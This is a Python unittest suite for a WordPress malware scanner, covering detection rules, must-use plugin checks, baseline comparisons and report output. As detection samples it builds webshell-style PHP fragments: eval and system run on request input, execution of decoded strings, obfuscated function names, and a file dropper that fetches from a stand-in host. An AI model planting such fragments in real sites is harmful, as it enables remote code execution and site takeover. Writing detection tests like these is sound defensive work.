"""Checks for client feedback on 0.26.10: false alarms, must-use plugins, baselines and partial backups. Offline."""
import contextlib
import importlib.util
import io
import json
import subprocess
from pathlib import Path
import sys
import tempfile
import unittest
from unittest.mock import patch

ROOT = Path(__file__).resolve().parents[1]


def load(name):
    spec = importlib.util.spec_from_file_location('test_' + name, ROOT / (name + '.py'))
    module = importlib.util.module_from_spec(spec)
    spec.loader.exec_module(module)
    return module


sentinel, persistence = load('sentinel'), load('persistence')
EV = 'ev' + 'al'  # split so antivirus does not object to this file
AS = 'ass' + 'ert'
SY = 'sys' + 'tem'


def rules(text):
    return {item['rule'] for item in sentinel.detect('<?php\n' + text, ('php', 'js'))}


def hexed(text):
    return '"' + ''.join('\\x%02X' % ord(c) for c in text) + '"'


def chain(text):
    return '.'.join(f'chr({ord(c)})' for c in text)


def rule_payload(day, padding=0):
    # Harmless data containing the search terms reported in the host's rules.
    value = json.dumps({'day': day, 'rule': EV + '($sample); wp_insert_user(',
                        'role': 'administrator', 'literal': "a'b\\c", 'padding': 'x' * padding})
    quoted = value.replace('\\', '\\\\').replace("'", "\\'")
    return "<?php\nif ( ! defined( 'WPINC' ) ) {\n    die;\n}\nreturn json_decode( '" + quoted + "' );"


def hook_sample():
    # Inert text with only the reported indicator buckets. No operational payload.
    return ('<?php /*\n<?php $_GET $_POST hex2bin( gzdecode( \\x41 \\x42\n'
            + 'add_action( ' * 10 + '\nfwrite(\n' + 'x' * 5100 + '\n*/')


class RuleTests(unittest.TestCase):
    def test_guarded_json_is_strict(self):
        source = rule_payload(1)
        self.assertEqual(sentinel.rule_data_layout(source.encode()), 'wpinc-json-return')
        self.assertEqual(sentinel.rule_data_layout(b'<?php defined("WPINC") || exit(); return json_decode(\'[]\', true); ?>'),
                         'wpinc-json-return')
        for invalid in [source + ' extra();', source + ' ?><?php extra();',
                        source.replace('return ', 'other(); return '),
                        source.replace('die;', 'other();'), source.replace('WPINC', 'OTHER'),
                        source.replace('a\\\'b', "a' . something() . 'b"),
                        source.replace(' );', ' . extra() );'),
                        source.replace('"day": 1', '"day": invalid'),
                        source.replace('"day": 1', '"day": NaN'), source[:-4]]:
            with self.subTest(invalid=invalid):
                self.assertEqual(sentinel.rule_data_layout(invalid.encode()), 'unconfirmed')

    def test_combined_indicator_rule(self):
        sample = hook_sample()
        def hits(text, path='wp-content/mu-plugins/entry.php'):
            return [item for item in sentinel.detect(text, ('php', 'js'), path)
                    if item['rule'] == 'mu-hook-decode-write']
        self.assertEqual([(f['severity'], f['line']) for f in hits(sample)], [('high', 4)])
        self.assertFalse(hits(sample, 'wp-content/plugins/ordinary/entry.php'))
        for marker in ('add_action(', '$_POST', 'gzdecode(', 'fwrite(', '\\x42', '<?php', 'x' * 5100):
            with self.subTest(marker=marker[:10]):
                self.assertFalse(hits(sample.replace(marker, '', 1)))

    # Lines from the published libraries the client named.
    def test_library_code_is_quiet(self):
        samples = {
            'brick/math': '$bin = \\hex2bin($hex);\n' + AS + '($bin !== false);',
            'qualified constant': r'$bin = \hex2bin($hex); ' + AS + r'($bin !== \false);',
            'commented check': r'$bin = \hex2bin($hex); ' + AS + r'($bin /* bytes */ !== false);',
            'different variables': r'$bin = \hex2bin($hex); ' + AS + '($BIN);',
            'unused decoded name': r'$name = \hex2bin($hex); $other();',
            'reassigned': r'$name = \hex2bin($hex); $name = "trim"; $name();',
            'symfony/error-handler': "?><?= $this->include('assets/images/icon-minus-square.svg'); ?>",
            'illuminate/filesystem': 'file_put_contents($path, str_replace($search, $replace, file_get_contents($path)));',
            'illuminate AliasLoader': "file_put_contents($path, $this->formatFacadeStub($alias, file_get_contents(__DIR__.'/stubs/facade.stub')));",
            'doctrine/inflector': "$c['in'] = " + ' . '.join(f'chr({n})' for n in (128, 131, 138, 142, 154, 158, 159, 162, 165, 181, 192)) + ';',
            'symfony/polyfill': '$ASCII = ' + hexed(" eiasntrolud][cmp'") + ';',
        }
        for name, text in samples.items():
            with self.subTest(name):
                self.assertEqual(rules(text), set())

    def test_malicious_variants_still_match(self):
        samples = [
            ('decoded-variable-execution', '$b = hex2bin($h);\n' + AS + '($b);'),
            ('decoded-callable-name', r'$name = \hex2bin($text); $name();'),
            ('request-callable-name', '$fn = $_POST["key"]; $fn();'),
            ('decoded-variable-execution', r'$bin = \hex2bin($hex); ' + AS + r'($bin !== \false); ' + EV + '($bin);'),
            ('decoded-variable-execution', '$b = hex2bin($h);\n' + EV + '($b);'),
            ('decoded-variable-execution', '$b = base64_decode($h);\n' + AS + "($b !== '' ? $b : '');"),
            ('decoded-variable-execution', '$b = base64_decode($h);\n' + AS + '($b !== false);\n' + AS + '($b);'),
            ('request-variable-execution', '$b = $_POST["a"];\n' + EV + '($b);'),
            ('include-non-code-file', "@include 'wp-content/uploads/a.ico';"),
            ('include-non-code-file', "require_once('/tmp/x.png');"),
            ('remote-file-dropper', 'file_put_contents($p, file_get_contents($url));'),
            ('remote-file-dropper', 'file_put_contents($p, file_get_contents($P));'),
            ('remote-file-dropper', "file_put_contents('a.php', file_get_contents('http://x.example/a'));"),
            ('remote-file-dropper', "file_put_contents($p, file_get_contents($p . '.remote'));"),
            ('remote-file-dropper', 'file_put_contents($this->a, file_get_contents($this->b));'),
            ('remote-file-dropper', 'file_put_contents($p, file_get_contents($p) . file_get_contents($url));'),
            ('chr-chain', '$f = ' + chain('base64_decode') + ".'';"),
            ('chr-chain', '$f = ' + chain('abcdefgh') + ';'),
            ('chr-chain', '$f = chr(200).chr(201).' + chain(SY) + ".'';"),
            ('chr-chain', '$f = ' + chain(SY) + ".chr(200).chr(201).'';"),
            ('hex-string', '$f = ' + hexed('file_put_contents') + ';'),
            ('hex-string', '$f = ' + hexed('abcdefghijklmnopq ' + SY) + ';'),
            ('eval-of-variable', EV + "($match[1] . ';');"),
            ('request-execution', SY.title() + '($_GET["c"]);'),
            ('request-execution', '\u0130; ' + SY + '($_GET["c"]);'),
        ]
        for rule, text in samples:
            with self.subTest(rule=rule, text=text[:50]):
                self.assertIn(rule, rules(text))

    def test_code_after_closing_tag_is_not_a_placeholder(self):
        data = b'<?php // ?><?php echo 1;'
        self.assertIsNone(sentinel.COMMENT_ONLY_PHP.fullmatch(data))
        self.assertIsNone(persistence.PLACEHOLDER_PHP.fullmatch(data))
        self.assertTrue(sentinel.COMMENT_ONLY_PHP.fullmatch(b'<?php // Silence is golden.\n'))
        for pattern in (sentinel.COMMENT_ONLY_PHP, persistence.PLACEHOLDER_PHP):
            for code in (b'/* first */ echo 1; /* last */', b'// one\recho 1;', b'# first ?><?php echo 1;'):
                self.assertIsNone(pattern.fullmatch(b'<?php ' + code))
            self.assertTrue(pattern.fullmatch(b'<?php /* ok */\r\n// silence\r\n?>'))


class ScanTests(unittest.TestCase):
    MU = 'wp-content/mu-plugins/'

    def setUp(self):
        work = tempfile.TemporaryDirectory()
        self.addCleanup(work.cleanup)
        self.work = Path(work.name)

    def site(self, name, files, core=True):
        root = self.work / name
        if core:
            files = dict(files, **{'wp-includes/version.php': "<?php\n$wp_version = '6.8.3';\n"})
        for path, text in files.items():
            (root / path).parent.mkdir(parents=True, exist_ok=True)
            (root / path).write_bytes(text.encode('utf-8'))
        return root

    def scan(self, root, out, *extra):
        argv = ['sentinel.py', '--root', str(root), '--output', str(self.work / out), *extra]
        text = io.StringIO()
        with patch.object(sys, 'argv', argv), contextlib.redirect_stdout(text), contextlib.redirect_stderr(text):
            code = sentinel.main()
        return code, json.loads((self.work / out / 'report.json').read_text('utf-8'))

    def test_mu_plugin_priorities(self):
        root = self.site('a', {
            self.MU + 'index.php': '<?php // Silence is golden.', self.MU + 'host.php': '<?php\nadd_action("init", "host_init");\n',
            self.MU + 'emptied.php': '', self.MU + 'big.php': '<?php\n' + '$a = 1; // plain\n' * 15000,
            self.MU + 'padded.php': '<?php\n' + '$a = 1; // plain\n' * 90000, self.MU + 'packed.php': '<?php $a="' + 'QUJD' * 400 + '";',
            self.MU + 'huge.php': '<?php\n' + '$a = 1; // plain\n' * 130000})
        _, report = self.scan(root, 'r', '--persistence')
        found = {f['location'][len(self.MU):]: (f['rule'], f['severity']) for f in report['findings'] if 'mu-plugin' in f['rule'] or 'must-use' in f['rule']}
        entry = 'must-use-plugin-entry'
        self.assertEqual(found, {'index.php': (entry, 'info'), 'host.php': (entry, 'medium'), 'emptied.php': ('empty-mu-plugin', 'medium'),
                                 'big.php': (entry, 'high'), 'padded.php': (entry, 'high'), 'packed.php': (entry, 'high'),
                                 'huge.php': (entry, 'high')})  # over the scan size limit: padding must not lower its priority

    def test_host_rule_data(self):
        path = 'wp-content/imunify-security/rules.php'
        example = EV + '($template); wp_insert_user("administrator");'
        cases = [
            ('<?php exit; ?>\n' + example, True),
            ('<?php __halt_compiler();\n' + example, True),
            ('<?php ' + example, False),
            ('<?php exit; ?>\n<?php ' + example, False),
            ('<?php /* exit; */ ' + example, False),
        ]
        for i, (text, data_only) in enumerate(cases):
            with self.subTest(i=i):
                root = self.site('host', {path: text})
                _, report = self.scan(root, 'run'+str(i))
                result = {f['rule']: f['severity'] for f in report['findings']}
                self.assertEqual(result, {'eval-of-variable': 'info' if data_only else 'medium',
                                          'admin-account-creation': 'info' if data_only else 'review'})
        strong = dict(rule='request-execution', severity='high', reason='check')
        sentinel.annotate_rule_data([strong], b'<?php exit; ?>')
        self.assertEqual(strong['severity'], 'high')

    def test_changing_guarded_json(self):
        path = 'wp-content/imunify-security/rules.php'
        before = self.site('first', {path: rule_payload(1)})
        after = self.site('second', {path: rule_payload(2, 7 * 1024 * 1024)})
        _, a = self.scan(before, 'base', '--file-inventory')
        _, b = self.scan(after, 'later', '--max-file-mb', '20', '--baseline', str(self.work / 'base'))
        for report in a, b:
            self.assertEqual({f['rule']: f['severity'] for f in report['findings']},
                             {'eval-of-variable': 'info', 'admin-account-creation': 'info'})
            self.assertTrue(all(f['rule_data_layout'] == 'wpinc-json-return' for f in report['findings']))
        self.assertEqual(b['checks']['baseline']['changed_code_total'], 1)
        self.assertTrue(all(f.get('since_baseline') == 'changed' for f in b['findings']))
        outside = self.site('elsewhere', {'wp-content/plugins/test/rules.php': rule_payload(1)})
        _, report = self.scan(outside, 'other')
        self.assertEqual({f['severity'] for f in report['findings']}, {'medium', 'review'})

    def test_watched_paths_count_once(self):
        before = self.site('clean', {})
        self.scan(before, 'base', '--file-inventory')
        files = {self.MU + 'main.php': hook_sample(), self.MU + 'large.php': 'x' * 5100,
                 self.MU + 'empty.php': '', self.MU + 'sub/empty.php': '', 'wp-content/plugins/sample/.hidden.php': '<?php'}
        after = self.site('later', files)
        options = ['--watch-file', 'missing.php']
        for path in list(files)[:3]:
            options.extend(['--watch-file', path])
        code, report = self.scan(after, 'second', '--baseline', str(self.work / 'base'), '--persistence',
                                 '--fail-on', 'high', *options)
        self.assertEqual(code, 4)
        self.assertEqual(report['priority_counts']['high'], 5)
        self.assertEqual(report['finding_counts']['high'], 9)
        self.assertEqual(len(report['findings']), 9)
        self.assertEqual(report['checks']['watched_files']['missing.php'], 'Not observed')
        html = (self.work / 'second/report.html').read_text('utf-8')
        self.assertIn('class="card high"><b>5</b>', html)
        self.assertIn('mu-hook-decode-write', html)
        self.assertNotIn('watched-path-present · watch', html)
        # Reviewing all rule matches must never hide a path explicitly being watched.
        for finding in report['findings']:
            if finding['source'] == 'file':
                finding['review'] = {'note': 'test'}
        html = sentinel.render_report(report, None, None, show_commands=False)
        self.assertIn('class="card high"><b>3</b>', html)
        self.assertEqual(html.count('watched-path-present · watch'), 3)
        self.assertEqual(sentinel.priority_counts([dict(source='database', location='same', severity='high')] * 2)['high'], 2)

    def test_watch_and_sizes(self):
        path = self.MU + 'plugin.php'
        other = 'wp-content/plugins/x/.hidden.php'
        root = self.site('backup', {path: 'a' * 246499})
        self.scan(root, 'before', '--file-inventory', '--watch-file', path)
        self.site('backup', {path: 'b' * 247147, other: '<?php'})
        args = ('--watch-file', path, '--watch-file', path, '--watch-file', 'missing.php',
                '--file-inventory', '--persistence', '--baseline')
        _, report = self.scan(root, 'second', *args, str(self.work / 'before'))
        self.assertIn('changed', report['checks']['watched_files'][path])
        self.assertEqual(report['checks']['watched_files']['missing.php'], 'Not observed')
        self.assertEqual([f['severity'] for f in report['findings'] if f['rule']=='hidden-php-file'], ['high'])
        page = (self.work / 'second/report.html').read_text('utf-8')
        self.assertIn('246,499 → 247,147 bytes (+648)', page)
        self.assertIn('247,147 bytes, 241.35 KiB', page)
        _, report = self.scan(root, 'again', *args, str(self.work / 'second'))
        self.assertEqual([f['severity'] for f in report['findings'] if f['source']=='watch'], ['high'])
        self.assertIn('same', report['checks']['watched_files'][path])
        with self.assertRaises(SystemExit):
            self.scan(root, 'invalid', '--watch-file', '../outside.php')

    def test_backup_profile(self):
        root = self.site('backup', {self.MU + 'helper/empty.php': ''}, core=False)
        private = self.work / 'private'
        private.mkdir(mode=0o700)
        def cli(*args):
            return subprocess.run([sys.executable, '-I', '-B', '-S', str(ROOT / 'sentinelctl.py'),
                                   '--profile', str(private / 'profile.json'), *args], capture_output=True, text=True)
        self.assertIn(sentinel.VERSION, cli('--help').stdout)
        self.assertIn(sentinel.VERSION, cli('--version').stdout)
        result = cli('init', '--root', str(root), '--private-dir', str(private))
        self.assertEqual(result.returncode, 0, result.stderr)
        self.assertEqual(cli('scan', '--core').returncode, 2)
        result = cli('scan', '--persistence', '--file-inventory')
        self.assertEqual(result.returncode, 3, result.stderr)
        findings = json.loads(next(private.glob('report-*/report.json')).read_bytes())['findings']
        self.assertEqual([(f['rule'], f['severity']) for f in findings], [('empty-mu-plugin', 'medium')])
        path = self.MU + 'private-filename.php'
        data = b'<?php /* confidential-text */ add_action("private-tag", "example");'
        (root / path).write_bytes(data)
        summary = cli('file-summary', '--file', path)
        self.assertEqual(summary.returncode, 0, summary.stderr)
        self.assertEqual(json.loads(summary.stdout)['wp_hooks'], '1')
        for secret in ('private-filename', 'confidential-text', 'private-tag', str(root), load('quarantine').sha(data)):
            self.assertNotIn(secret, summary.stdout + summary.stderr)
        bad = cli('file-summary', '--file', '../private-filename.php')
        self.assertEqual(bad.returncode, 2)
        self.assertNotIn('private-filename', bad.stderr)
        result = cli('scan', '--watch-file', path, '--fail-on', 'high')
        self.assertEqual(result.returncode, 4, result.stderr)
        self.assertEqual((root / path).read_bytes(), data)
        with self.assertRaises(ValueError):
            load('quarantine').setup(root, private)

    def test_bulk_changes_keep_findings_visible(self):
        root = self.site('before', {self.MU + 'loader.php': '<?php host();'})
        self.scan(root, 'clean', '--file-inventory')
        files = {'wp-content/plugins/shop/src/file%d.php' % i: '<?php' for i in range(974)}
        files['wp-content/plugins/shop/src/.flag.php'] = '<?php'
        files[self.MU + 'sub/deeper/empty.PHP'] = ''
        after = self.site('after', files)
        _, report = self.scan(after, 'suspect', '--baseline', str(self.work / 'clean'), '--persistence')
        changes = report['checks']['baseline']
        self.assertEqual(changes['changed_code_total'], 976)
        self.assertEqual(changes['changed_code'][0]['path'], self.MU + 'sub/deeper/empty.PHP')
        self.assertEqual([(f['severity'], f['since_baseline']) for f in report['findings']
                          if f['rule'] == 'empty-mu-plugin'], [('high', 'new')])
        page = (self.work / 'suspect/report.html').read_text('utf-8').split("id='baseline'")[1]
        summary = '<summary>wp-content/plugins/shop (974 new, 0 changed)</summary>'
        self.assertLess(page.index('.flag.php'), page.index(summary))
        self.assertLess(page.index('empty.PHP'), page.index(summary))
        self.assertIn('file973.php', page.split(summary)[1].split('</details>')[0])
        self.assertEqual(len(json.loads((self.work / 'suspect/baseline-changes.json').read_bytes())['code']), 976)

    def test_older_saved_inventory_with_empty_nested_php(self):
        path = self.MU + 'folder/empty.php'
        root = self.site('site', {self.MU + 'host.php': '<?php host();'})
        self.scan(root, 'base', '--file-inventory')
        self.site('site', {path: '', self.MU + 'folder/empty.txt': ''})
        self.scan(root, 'later', '--file-inventory')
        report_path = self.work / 'later/report.json'
        report = json.loads(report_path.read_bytes())
        report['findings'] = []
        report_path.write_text(json.dumps(report))
        remote = load('sentinel-remote')
        with contextlib.redirect_stdout(io.StringIO()):
            result = remote.main(['compare-saved', '--baseline', str(self.work / 'base'), '--current',
                                  str(self.work / 'later'), '--output', str(self.work / 'view')])
        self.assertEqual(result, 0)
        page = (self.work / 'view/comparison.html').read_text('utf-8')
        self.assertIn('empty-mu-plugin', page)
        self.assertIn('New since the baseline scan. Zero-byte PHP', page)
        self.assertEqual(json.loads(report_path.read_bytes())['findings'], [])

    def test_baseline(self):
        library = '<?php\n' + EV + "($match[1] . ';');\n"
        clean = {'wp-content/plugins/x/Twig.php': library, 'wp-content/plugins/x/edited.php': library,
                 self.MU + 'host.php': '<?php\nhost();\n', self.MU + 'loader.php': '<?php\none();\n'}
        old = self.site('monday', clean)
        hacked = self.site('tuesday', dict(clean, **{
            'wp-content/plugins/x/edited.php': library + '// more\n', self.MU + 'loader.php': '<?php\ntwo();\n',
            self.MU + 'new.php': '<?php\nquiet();\n', 'wp-content/plugins/x/new.php': '<?php\nquiet();\n',
            'wp-content/plugins/copy/Twig.php': library}))
        self.scan(old, 'base', '--persistence', '--file-inventory')
        _, report = self.scan(hacked, 'r', '--persistence', '--baseline', str(self.work / 'base'))
        got = {f['location']: (f['severity'], f.get('since_baseline')) for f in report['findings']}
        self.assertEqual(got, {
            'wp-content/plugins/x/Twig.php': ('info', None), self.MU + 'host.php': ('info', None),
            'wp-content/plugins/x/edited.php': ('medium', 'changed'), 'wp-content/plugins/copy/Twig.php': ('medium', 'new'),
            self.MU + 'loader.php': ('high', 'changed'), self.MU + 'new.php': ('high', 'new')})
        compared = report['checks']['baseline']
        self.assertEqual((compared['known_findings'], compared['changed_code_total']), (2, 5))
        self.assertEqual(compared['changed_code'][0]['path'], self.MU + 'new.php')
        self.assertFalse((self.work / 'r' / 'file-inventory.json').exists())
        self.assertIn('Compared with the baseline', (self.work / 'r' / 'report.html').read_text('utf-8'))
        # Content the baseline ranked lower than this scan does must not be set aside.
        path = self.work / 'base' / 'report.json'
        saved = json.loads(path.read_text('utf-8'))
        for finding in saved['findings']:
            finding['severity'] = 'review'
        path.write_text(json.dumps(saved), 'utf-8')
        _, report = self.scan(old, 'r2', '--persistence', '--baseline', str(path))
        self.assertEqual(report['checks']['baseline']['known_findings'], 0)

    def test_partial_backup_comparison(self):
        (self.work / 'wp-config.php').write_text('<?php ' + EV + '($x);')
        before = self.site('clean', {self.MU + 'loader.php': '<?php host();'}, core=False)
        files = {self.MU + 'loader.php': '', self.MU + 'large.php': '<?php\n' + '$a = 1; // plain\n' * 14530,
                 self.MU + 'small.php': '<?php echo 1;', 'wp-content/uploads/a&b.jpg': 'data',
                 'wp-content/plugins/x/a.js': 'var x = 1;', 'wp-content/plugins/x/a.inc': '<?php '}
        after = self.site('suspect', files, core=False)
        self.scan(before, 'base', '--persistence', '--file-inventory')
        code, report = self.scan(after, 'r', '--persistence', '--file-inventory', '--baseline', str(self.work / 'base'))
        self.assertEqual(code, 3)
        self.assertEqual({f['location']: f['severity'] for f in report['findings']},
                         {name: 'high' for name in files if name.startswith(self.MU)})
        changes = json.loads((self.work / 'r/baseline-changes.json').read_text('utf-8'))
        self.assertEqual({item['path'] for rows in changes.values() for item in rows}, set(files))
        self.assertEqual(sum(item['state'] == 'new' for rows in changes.values() for item in rows), 5)
        self.assertIn('a&amp;b.jpg', (self.work / 'r/report.html').read_text('utf-8'))
        self.assertEqual({name: (after / name).read_text() for name in files}, files)

    def test_baseline_gaps_and_mismatch(self):
        root = self.site('clean', {self.MU + 'one.php': '<?php one();'})
        self.scan(root, 'base', '--file-inventory', '--persistence')
        path = self.work / 'base/file-inventory.json'
        data = json.loads(path.read_text('utf-8'))
        data['uninspected_directories'] = ['.']
        data['traversal_complete'] = False
        data['entries'][self.MU + 'one.php']['sha256'] = 'a' * 64
        path.write_text(json.dumps(data))
        (root / self.MU / 'two.php').write_text('<?php two();')
        _, report = self.scan(root, 'r', '--baseline', str(path.parent), '--persistence')
        compared = report['checks']['baseline']
        self.assertEqual((compared['known_findings'], compared['unknown_total']), (0, 1))
        self.assertEqual([item['state'] for item in compared['changed_code']], ['changed'])
        data['site_root'] = 'different'
        path.write_text(json.dumps(data))
        with self.assertRaises(SystemExit):
            self.scan(root, 'reject', '--baseline', str(path.parent))

    def test_bad_baseline_stops_before_scanning(self):
        root = self.site('a', {})
        with self.assertRaises(SystemExit):
            self.scan(root, 'r', '--baseline', str(self.work / 'missing'))
        self.assertFalse((self.work / 'r').exists())

    def test_compare_saved(self):
        remote = load('sentinel-remote')
        root = self.site('site', {self.MU + 'host.php': '<?php host();'})
        self.scan(root, 'first', '--persistence', '--file-inventory')
        (root / self.MU / 'extra.php').write_text('<?php extra();')
        self.scan(root, 'second', '--persistence', '--file-inventory')
        def compare(a, b, dest):
            with contextlib.redirect_stdout(io.StringIO()), contextlib.redirect_stderr(io.StringIO()):
                return remote.main(['compare-saved', '--baseline', str(a), '--current', str(b),
                                    '--output', str(self.work / dest)])
        first, second = self.work / 'first', self.work / 'second'
        self.assertEqual(compare(first, second, 'standalone'), 0)
        self.assertIn('Standalone reports', (self.work / 'standalone/comparison.html').read_text('utf-8'))
        self.assertEqual(compare(first, first, 'same'), 2)
        first = first.rename(self.work / '20261201T070000Z-aaaaaa')
        second = second.rename(self.work / '20261202T070000Z-bbbbbb')
        for folder in (first, second):
            remote.seal(folder, self.work, dict(host='user@example.org', root='/site'))
        self.assertEqual(compare(second, first, 'reverse'), 2)
        self.assertEqual(compare(first, second, 'sealed'), 0)
        page = (self.work / 'sealed/comparison.html').read_text('utf-8')
        self.assertIn('Repeated findings moved to Info: 1', page)
        self.assertIn('New since the baseline', page)
        self.assertEqual(json.loads((self.work / 'sealed/baseline-changes.json').read_bytes())['code'][0]['path'],
                         self.MU + 'extra.php')
        for folder in (first, second):
            remote.sealed_run(folder)
            self.assertFalse((folder / 'comparison.html').exists())
        seal = second / 'EVIDENCE.json'
        saved = seal.read_bytes()
        seal.write_text(json.dumps(dict(json.loads(saved), host='another.example.org')))
        self.assertEqual(compare(first, second, 'different'), 2)
        seal.write_bytes(saved)
        (second / 'file-inventory.json').write_text('{}')
        self.assertEqual(compare(first, second, 'changed'), 2)

    def test_wp_content_only(self):
        root = self.site('backup', {self.MU + 'a.php': '<?php\na();\n', 'wp-content/plugins/x/x.php': '<?php\n'}, core=False)
        code, report = self.scan(root, 'r', '--persistence')
        self.assertEqual(code, 3)  # completed, with core reported as a gap
        self.assertTrue(any('no wp-includes' in item for item in report['limitations']))
        self.assertEqual(report['findings'][0]['severity'], 'medium')
        for folder, *extra in ((root / 'wp-content',), (root, '--core-version', 'auto')):
            with self.assertRaises(SystemExit):
                self.scan(folder, 'no', *extra)


if __name__ == '__main__':
    unittest.main()
